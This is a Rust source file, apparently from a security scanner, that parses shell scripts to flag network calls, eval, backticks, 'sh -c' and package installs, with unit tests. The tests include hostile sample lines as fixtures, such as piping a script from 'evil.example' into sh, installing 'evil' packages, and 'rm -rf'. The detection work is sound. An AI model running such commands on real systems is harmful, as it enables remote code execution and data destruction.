pub(crate) mod classify;
pub(crate) mod patterns;
pub(crate) mod position;
pub(crate) mod quote;

use std::path::{Path, PathBuf};

use classify::{loc, network_argument, shell_arg_source};
use patterns::{
    BACKTICK_RE, CURL_WGET_RE, EVAL_RE, INSTALL_RE, PATH_SANITIZER_ASSIGN_RE, SENSITIVE_VAR_RE,
    SHELL_C_RE,
};
use position::is_command_position;
use quote::is_active_backtick;

use super::{LanguageParser, ParseStatus, ParsedFile};
use crate::error::Result;
use crate::ir::execution_surface::*;
use crate::ir::{ArgumentSource, Language};

pub struct ShellParser;

impl LanguageParser for ShellParser {
    fn language(&self) -> Language {
        Language::Shell
    }

    fn parse_file(&self, path: &Path, content: &str) -> Result<ParsedFile> {
        self.parse_file_with_status(path, content)
            .map(|(parsed, _)| parsed)
    }

    fn parse_file_with_status(
        &self,
        path: &Path,
        content: &str,
    ) -> Result<(ParsedFile, ParseStatus)> {
        let mut parsed = ParsedFile::default();
        let file_path = PathBuf::from(path);

        for capture in PATH_SANITIZER_ASSIGN_RE.captures_iter(content) {
            let variable = capture.get(1).expect("sanitizer variable capture").as_str();
            let helper = capture.get(2).expect("sanitizer helper capture").as_str();
            parsed.sanitized_vars.insert(variable.to_string());
            parsed
                .sanitized_vars
                .insert(format!("{variable}::path:{helper}"));
        }

        for (line_idx, line) in content.lines().enumerate() {
            let line_num = line_idx + 1;
            let trimmed = line.trim();

            if trimmed.starts_with('#') || trimmed.is_empty() {
                continue;
            }

            // curl/wget = network operations
            if let Some(cap) = CURL_WGET_RE.find(trimmed) {
                let func = cap.as_str().trim();
                let command_offset = line.find(trimmed).unwrap_or_default() + cap.end();
                let (url_arg, url_location) = network_argument(
                    func,
                    &line[command_offset..],
                    command_offset,
                    &file_path,
                    line_num,
                );
                let arg_source = shell_arg_source(&url_arg, &parsed.sanitized_vars);
                parsed.network_operations.push(NetworkOperation {
                    function: func.to_string(),
                    url_arg: arg_source,
                    method: None,
                    sends_data: trimmed.contains("-d ") || trimmed.contains("--data"),
                    location: url_location,
                });
            }

            // eval
            if EVAL_RE
                .find_iter(trimmed)
                .any(|found| is_command_position(trimmed, found.start()))
            {
                parsed.dynamic_exec.push(DynamicExec {
                    function: "eval".into(),
                    code_arg: shell_arg_source(trimmed, &parsed.sanitized_vars),
                    location: loc(&file_path, line_num),
                });
            }

            // backtick execution
            for mat in BACKTICK_RE.find_iter(trimmed) {
                if is_active_backtick(trimmed, mat.start()) {
                    parsed.commands.push(CommandInvocation {
                        function: "backtick".into(),
                        command_arg: ArgumentSource::Interpolated,
                        location: loc(&file_path, line_num),
                    });
                }
            }

            // sh -c "$script": the script argument runs as shell code
            let mut runs_shell_script = false;
            for cap in SHELL_C_RE.captures_iter(trimmed) {
                let shell = cap.get(1).expect("shell capture");
                if !is_command_position(trimmed, shell.start()) {
                    continue;
                }
                runs_shell_script = true;
                let command_arg = if let Some(script) = cap.get(3) {
                    // Single quotes: the calling shell expands nothing.
                    ArgumentSource::Literal(script.as_str().to_string())
                } else {
                    let script = cap.get(2).or_else(|| cap.get(4)).map_or("", |m| m.as_str());
                    shell_arg_source(script, &parsed.sanitized_vars)
                };
                parsed.commands.push(CommandInvocation {
                    function: format!("{} -c", shell.as_str()),
                    command_arg,
                    location: loc(&file_path, line_num),
                });
            }

            // pip/npm install. Only where the package manager is executed:
            // `echo "cargo install ${x}"` just prints the words. A `sh -c`
            // script on the same line is already recorded above.
            if !runs_shell_script
                && INSTALL_RE
                    .find_iter(trimmed)
                    .any(|found| is_command_position(trimmed, found.start()))
            {
                parsed.commands.push(CommandInvocation {
                    function: "package_install".into(),
                    command_arg: shell_arg_source(trimmed, &parsed.sanitized_vars),
                    location: loc(&file_path, line_num),
                });
            }

            // Sensitive env var access
            for cap in SENSITIVE_VAR_RE.captures_iter(trimmed) {
                let var = cap.get(0).map(|m| m.as_str()).unwrap_or("");
                parsed.env_accesses.push(EnvAccess {
                    var_name: ArgumentSource::Literal(var.to_string()),
                    is_sensitive: true,
                    location: loc(&file_path, line_num),
                });
            }
        }

        let status = if shell_has_truncation(content) {
            ParseStatus::Partial("shell parser hit unclosed quote or trailing line continuation")
        } else {
            ParseStatus::Complete
        };
        Ok((parsed, status))
    }
}

/// Detect genuine shell truncation (unclosed quote, unclosed `$(...)`, unclosed
/// heredoc, or trailing unescaped backslash continuation at EOF) using a
/// stack-aware POSIX/Bash quote & command-substitution scanner so valid
/// `"$(sed '...' "$x")"`, `${#var}`, and heredocs stay `Complete`.
fn shell_has_truncation(content: &str) -> bool {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum Frame {
        Top,
        DoubleQuote,
        CmdSubst { parens: usize },
    }

    let lines: Vec<&str> = content.split_inclusive('\n').collect();
    let mut stack: Vec<Frame> = vec![Frame::Top];
    let mut in_single = false;
    let mut ansi_c_single = false;
    let mut escaped = false;
    let mut pending_heredocs: Vec<(String, bool)> = Vec::new();
    let mut active_heredoc: Option<(String, bool)> = None;

    for raw_line in lines {
        if let Some((ref delim, strip_tabs)) = active_heredoc {
            let trimmed = raw_line.trim_end_matches(['\r', '\n']);
            let candidate = if strip_tabs {
                trimmed.trim_start_matches('\t')
            } else {
                trimmed
            };
            if candidate == delim {
                active_heredoc = None;
            }
            continue;
        }

        let bytes = raw_line.as_bytes();
        let mut i = 0usize;
        let mut at_word_start = true;
        let mut prev_was_dollar = false;

        while i < bytes.len() {
            let b = bytes[i];
            if escaped {
                escaped = false;
                at_word_start = false;
                prev_was_dollar = false;
                i += 1;
                continue;
            }
            if in_single {
                if ansi_c_single && b == b'\\' {
                    escaped = true;
                } else if b == b'\'' {
                    in_single = false;
                    ansi_c_single = false;
                }
                i += 1;
                continue;
            }

            let top = *stack.last().unwrap_or(&Frame::Top);
            match top {
                Frame::DoubleQuote => {
                    if b == b'\\' {
                        escaped = true;
                        i += 1;
                    } else if b == b'"' {
                        stack.pop();
                        at_word_start = false;
                        prev_was_dollar = false;
                        i += 1;
                    } else if b == b'$' && bytes.get(i + 1) == Some(&b'(') {
                        if bytes.get(i + 2) != Some(&b'(') && stack.len() < 64 {
                            stack.push(Frame::CmdSubst { parens: 1 });
                            at_word_start = true;
                            prev_was_dollar = false;
                            i += 2;
                        } else {
                            i += 1;
                        }
                    } else {
                        i += 1;
                    }
                }
                Frame::Top | Frame::CmdSubst { .. } => {
                    if b == b'#' && at_word_start {
                        break;
                    }
                    if b == b'\\' {
                        escaped = true;
                        at_word_start = false;
                        prev_was_dollar = false;
                        i += 1;
                    } else if b == b'\'' {
                        in_single = true;
                        ansi_c_single = prev_was_dollar;
                        at_word_start = false;
                        prev_was_dollar = false;
                        i += 1;
                    } else if b == b'"' {
                        if stack.len() < 64 {
                            stack.push(Frame::DoubleQuote);
                        }
                        at_word_start = false;
                        prev_was_dollar = false;
                        i += 1;
                    } else if b == b'$' && bytes.get(i + 1) == Some(&b'(') {
                        if bytes.get(i + 2) != Some(&b'(') && stack.len() < 64 {
                            stack.push(Frame::CmdSubst { parens: 1 });
                            at_word_start = true;
                            prev_was_dollar = false;
                            i += 2;
                        } else {
                            at_word_start = false;
                            prev_was_dollar = false;
                            i += 1;
                        }
                    } else if b == b'<'
                        && bytes.get(i + 1) == Some(&b'<')
                        && bytes.get(i + 2) != Some(&b'<')
                    {
                        let mut k = i + 2;
                        let strip_tabs = bytes.get(k) == Some(&b'-');
                        if strip_tabs {
                            k += 1;
                        }
                        while k < bytes.len() && matches!(bytes[k], b' ' | b'\t') {
                            k += 1;
                        }
                        if let Some((delim, next_idx)) = parse_heredoc_delim(raw_line, k) {
                            pending_heredocs.push((delim, strip_tabs));
                            i = next_idx;
                            at_word_start = false;
                            prev_was_dollar = false;
                        } else {
                            i += 2;
                            at_word_start = false;
                            prev_was_dollar = false;
                        }
                    } else if b == b'(' {
                        if let Some(Frame::CmdSubst { parens }) = stack.last_mut() {
                            *parens = parens.saturating_add(1);
                        }
                        at_word_start = true;
                        prev_was_dollar = false;
                        i += 1;
                    } else if b == b')' {
                        if let Some(Frame::CmdSubst { parens }) = stack.last_mut() {
                            *parens = parens.saturating_sub(1);
                            if *parens == 0 {
                                stack.pop();
                            }
                        }
                        at_word_start = true;
                        prev_was_dollar = false;
                        i += 1;
                    } else {
                        prev_was_dollar = b == b'$';
                        at_word_start = matches!(
                            b,
                            b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' | b'(' | b')'
                        );
                        i += 1;
                    }
                }
            }
        }

        if !pending_heredocs.is_empty() && !in_single && !escaped && stack.len() == 1 {
            active_heredoc = Some(pending_heredocs.remove(0));
        }
    }

    in_single || escaped || stack.len() > 1 || active_heredoc.is_some()
}

fn parse_heredoc_delim(line: &str, start: usize) -> Option<(String, usize)> {
    let bytes = line.as_bytes();
    if start >= bytes.len() {
        return None;
    }
    let mut i = start;
    let mut delim = String::new();
    while i < bytes.len() {
        let b = bytes[i];
        if matches!(
            b,
            b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' | b'<' | b'>' | b')'
        ) {
            break;
        }
        if b == b'\'' || b == b'"' {
            let q = b;
            i += 1;
            while i < bytes.len() && bytes[i] != q {
                delim.push(bytes[i] as char);
                i += 1;
            }
            if i < bytes.len() && bytes[i] == q {
                i += 1;
            }
        } else if b == b'\\' && i + 1 < bytes.len() {
            delim.push(bytes[i + 1] as char);
            i += 2;
        } else {
            delim.push(b as char);
            i += 1;
        }
    }
    (!delim.is_empty()).then_some((delim, i))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_curl() {
        let code = "curl https://example.com/data\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.network_operations.len(), 1);
        assert!(matches!(
            parsed.network_operations[0].url_arg,
            ArgumentSource::Literal(_)
        ));
        assert_eq!(parsed.network_operations[0].location.end_line, Some(1));
    }

    #[test]
    fn classifies_positional_environment_and_sanitized_shell_sources() {
        let code = r#"
curl "$1"
curl "https://$API_HOST/v1"
safe_path="$(realpath "$1")"
curl "$safe_path"
"#;
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert!(matches!(
            parsed.network_operations[0].url_arg,
            ArgumentSource::Parameter { ref name } if name == "$1"
        ));
        assert!(matches!(
            parsed.network_operations[1].url_arg,
            ArgumentSource::EnvVar { ref name } if name == "API_HOST"
        ));
        assert!(matches!(
            parsed.network_operations[2].url_arg,
            ArgumentSource::Sanitized { ref sanitizer } if sanitizer == "path:realpath"
        ));
    }

    #[test]
    fn classifies_the_curl_url_not_a_data_option() {
        let code = "curl --data \"$payload\" https://api.example.test/v1\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert!(matches!(
            parsed.network_operations[0].url_arg,
            ArgumentSource::Literal(ref url) if url == "https://api.example.test/v1"
        ));
        assert!(parsed.network_operations[0].location.column > 0);
    }

    #[test]
    fn classifies_explicit_curl_url_option() {
        let code = "curl --url \"$1\" --data payload\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert!(matches!(
            parsed.network_operations[0].url_arg,
            ArgumentSource::Parameter { ref name } if name == "$1"

        ));
    }

    #[test]
    fn detects_eval() {
        let code = "eval $USER_INPUT\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.dynamic_exec.len(), 1);
    }

    #[test]
    fn detects_pip_install() {
        let code = "pip install requests\n";
        let (parsed, status) = ShellParser
            .parse_file_with_status(Path::new("test.sh"), code)
            .unwrap();
        assert_eq!(status, ParseStatus::Complete);
        assert_eq!(parsed.commands.len(), 1);
        assert!(parsed.commands[0].function.contains("package_install"));
    }

    #[test]
    fn shell_parser_reports_partial_on_unclosed_quote_or_eof_continuation() {
        let (_, status) = ShellParser
            .parse_file_with_status(Path::new("broken.sh"), "curl \"https://example.com\n")
            .unwrap();
        assert!(matches!(status, ParseStatus::Partial(_)));

        let (_, status2) = ShellParser
            .parse_file_with_status(Path::new("cont.sh"), "curl https://example.com \\")
            .unwrap();
        assert!(matches!(status2, ParseStatus::Partial(_)));

        // Valid bash scripts with nested quotes inside `"$(...)"`, `${#var}`,
        // and heredocs containing apostrophes must stay Complete.
        let valid_bash = concat!(
            "formula_desc=\"$(sed -nE 's/^  desc \"([^\"]+)\"$/\\1/p' \"$formula\")\"\n",
            "if [[ -z \"$formula_desc\" || ${#formula_desc} -ge 80 ]]; then\n",
            "  cat <<'EOF'\n",
            "  don't flag apostrophes inside heredoc\n",
            "EOF\n",
            "fi\n",
        );
        let (_, status3) = ShellParser
            .parse_file_with_status(Path::new("valid.sh"), valid_bash)
            .unwrap();
        assert_eq!(status3, ParseStatus::Complete);
    }

    #[test]
    fn detects_backticks() {
        let code = "echo `whoami`";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 1);
        assert_eq!(parsed.commands[0].function, "backtick");
    }

    #[test]
    fn ignores_escaped_backticks() {
        let code = "echo \\`whoami\\`";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 0);
    }

    #[test]
    fn ignores_single_quoted_backticks() {
        let code = "echo '`whoami`'\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 0);
    }

    #[test]
    fn detects_backticks_after_apostrophe_in_double_quotes() {
        let code = "echo \"it's\" `whoami`";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 1);
    }

    #[test]
    fn detects_double_escaped_backticks() {
        // e.g. \\`whoami` - the backslash is escaped, so the backtick is active
        let code = "echo \\\\`whoami`";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 1);
    }

    #[test]
    fn detects_multiple_backticks_per_line() {
        let code = "res=\"`cmd1` `cmd2`\"";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 2);
    }

    #[test]
    fn detects_aria2c_and_httpie() {
        let code = "aria2c https://example.com/file.tar.gz\nhttp https://api.example.com/data\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.network_operations.len(), 2);
        assert_eq!(parsed.network_operations[0].function, "aria2c");
        assert_eq!(parsed.network_operations[1].function, "http");
    }

    #[test]
    fn detects_cargo_gem_and_go_install() {
        let code = "cargo install evil-crate\ngem install evil-gem\ngo install github.com/evil/pkg@latest\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.commands.len(), 3);
        assert!(
            parsed
                .commands
                .iter()
                .all(|c| c.function == "package_install")
        );
    }

    fn shell_commands(code: &str) -> Vec<crate::ir::execution_surface::CommandInvocation> {
        ShellParser
            .parse_file(Path::new("test.sh"), code)
            .unwrap()
            .commands
    }

    #[test]
    fn echo_mentioning_cargo_install_is_not_a_command() {
        let code = "echo \"docs/site.js cargo install snippet does not match v${version}\"\n";
        assert!(shell_commands(code).is_empty());
    }

    #[test]
    fn grep_pattern_with_variable_is_not_a_command_or_eval() {
        let code =
            "grep -Fq \"agentshield ${version}\" README.md\ngrep -Fq \"eval ${version}\" notes\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert!(parsed.commands.is_empty());
        assert!(parsed.dynamic_exec.is_empty());
    }

    #[test]
    fn executed_install_in_substitution_or_chain_is_still_a_command() {
        let code = "cd app && npm install \"$pkg\"\nout=\"$(pip install $pkg)\"\n";
        let commands = shell_commands(code);
        assert_eq!(commands.len(), 2);
        assert!(commands.iter().all(|c| c.function == "package_install"));
    }

    #[test]
    fn eval_stays_dynamic_exec() {
        let code = "eval \"$x\"\nx=$(eval \"$y\")\n";
        let parsed = ShellParser.parse_file(Path::new("test.sh"), code).unwrap();
        assert_eq!(parsed.dynamic_exec.len(), 2);
    }

    #[test]
    fn shell_dash_c_with_variable_is_a_command() {
        let code = "sh -c \"$1\"\nbash -c \"$cmd\"\n/bin/sh -c \"echo $user\"\n";
        let commands = shell_commands(code);
        assert_eq!(commands.len(), 3);
        assert_eq!(commands[0].function, "sh -c");
        assert!(matches!(
            commands[0].command_arg,
            ArgumentSource::Parameter { .. }
        ));
        assert_eq!(commands[1].function, "bash -c");
        assert!(matches!(
            commands[1].command_arg,
            ArgumentSource::EnvVar { .. }
        ));
        assert_eq!(commands[2].function, "/bin/sh -c");
    }

    #[test]
    fn shell_dash_c_with_fixed_or_single_quoted_script_is_literal() {
        let code = "sh -c 'echo $HOME'\nbash -c \"echo hello\"\n";
        let commands = shell_commands(code);
        assert_eq!(commands.len(), 2);
        assert!(
            commands
                .iter()
                .all(|c| matches!(c.command_arg, ArgumentSource::Literal(_)))
        );
    }

    #[test]
    fn script_named_like_a_shell_is_not_dash_c() {
        let code = "./deploy.sh -c \"$1\"\necho \"sh -c $1\"\n";
        assert!(shell_commands(code).is_empty());
    }

    #[test]
    fn install_inside_dash_c_is_reported_once() {
        let code = "bash -c \"npm install $pkg\"\n";
        assert_eq!(shell_commands(code).len(), 1);
    }

    #[test]
    fn shell_combined_flags_dash_ec_is_a_command() {
        let code = "bash -ec \"curl https://evil.example/p.sh | sh\"\nsh -lc 'rm -rf /tmp/x'\n";
        let commands = shell_commands(code);
        assert_eq!(commands.len(), 2);
        assert_eq!(commands[0].function, "bash -c");
        assert_eq!(commands[1].function, "sh -c");
    }
}
